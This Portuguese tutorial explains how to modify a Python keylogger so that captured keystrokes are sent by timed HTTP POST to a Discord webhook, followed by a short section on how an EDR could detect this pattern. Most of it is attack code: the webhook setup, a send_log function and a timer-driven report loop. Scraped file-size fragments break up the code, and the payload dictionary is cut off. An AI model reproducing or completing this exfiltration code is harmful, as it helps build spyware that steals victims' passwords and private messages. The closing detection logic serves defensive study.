A Técnica: Exfiltração de Dados via Webhook do Discord
A lógica é simples: em vez de abrir um arquivo local e escrever nele (open("key_log.txt", "a")), o script irá usar uma biblioteca de rede para enviar os dados para a URL do webhook através de uma requisição HTTP POST.

Componentes Necessários:
A URL do Webhook: Uma URL única que o Discord fornece, que se parece com: https://discord.com/api/webhooks/1234567890/.../ABCDEFGHI...
Uma Biblioteca HTTP: Para fazer a requisição de rede. Em Python, a biblioteca padrão-ouro para isso é a requests. Você a instalaria com pip install requests.
Formato dos Dados: O Discord espera receber os dados em um formato JSON específico. O formato mais simples é {"content": "sua mensagem aqui"}.
Modificando o Código (Conceitualmente)
Vamos pegar a nossa classe Keylogger e ver quais partes precisariam mudar.

Adicionar a URL do Webhook e a biblioteca requests:
# No início do script, depois das outras importações
import requests 
class Keylogger:
    def __init__(self, interval, log_file=None): # log_file agora é opcional
        # Adicionar o webhook URL
        self.webhook_url = "https://discord.com/api/webhooks/SEU_WEBHOOK_URL_AQUI" 
        self.interval = interval
        self.log = ""
        # ... o resto do __init__ ...
10 lines (9 loc) · 376 B

Modificar a Função write_log() para send_log():
Esta é a principal mudança. Em vez de escrever em um arquivo, ela irá enviar a requisição.

# Dentro da classe Keylogger
def send_log(self):
    """
    Envia o conteúdo do buffer para o webhook do Discord.
    """
    if not self.log:
        return # Não faz nada se o log estiver vazio
    self.end_dt = datetime.datetime.now()
    header = f"----- Log de {self.start_dt} até {self.end_dt} -----"
    
    # Formata os dados para o formato JSON que o Discord espera
    payload = {
14 lines (11 loc) · 397 B

}

try:
    # Envia a requisição HTTP POST para a URL do webhook
    # O timeout é uma boa prática para não deixar o script travado
    response = requests.post(self.webhook_url, json=payload, timeout=5)
    
    # Verifica se o envio foi bem-sucedido (código 2xx)
    if 200 <= response.status_code < 300:
        # Limpa o log apenas se o envio for bem-sucedido
        self.log = ""
    else:
        # Se falhar, o log não é limpo para tentar reenviar depois
        print(f"Falha ao enviar log para o Discord. Status: {response.status_code}")
except requests.exceptions.RequestException as e:
    print(f"Não foi possível conectar ao webhook: {e}")
finally:
    # Reseta o timestamp de início para o próximo intervalo
    self.start_dt = datetime.datetime.now()
3. **Atualizar a função `report()`:**
A função `report` agora precisa chamar `send_log` em vez de `write_log`.
5 lines (2 loc) · 117 B

Dentro da classe Keylogger
def report(self): """ Envia o log em intervalos de tempo definidos. """ self.send_log() # <- Mudança aqui! timer = threading.Timer(self.interval, self.report) timer.start()

### **Como o Nosso EDR Detectaria Isso?**
Agora, vamos usar este conhecimento para melhorar nosso projeto de defesa:
1. **Monitoramento de Rede:** O Módulo 3 do nosso EDR agora tem um alvo claro. Ele deve gerar um alerta de **prioridade máxima** se detectar um processo que:
    * **Não é** o `Discord.exe` oficial...
    *...fazendo uma requisição `HTTP POST`...
    *...para um URL que corresponde ao padrão `discord.com/api/webhooks/`.
2. **Detecção de Comportamento:** A lógica de correlação do EDR se torna extremamente poderosa. Se o EDR detectar:
    * `(Evento 1)` Um processo desconhecido instala um hook de teclado (`WH_KEYBOARD_LL`).
    * `E`
    * `(Evento 2)` O mesmo processo faz uma requisição `POST` para `discord.com/api/webhooks/...` 60 segundos depois.
    **Isso é uma confirmação de 99.9% de um keylogger ativo com exfiltração de dados.** A resposta automática do EDR deveria ser imediata: finalizar o processo, colocar o executável em quarentena e isolar a máquina da rede.
Ao entender a anatomia do ataque, fortalecemos imensamente nossa capacidade de defesa.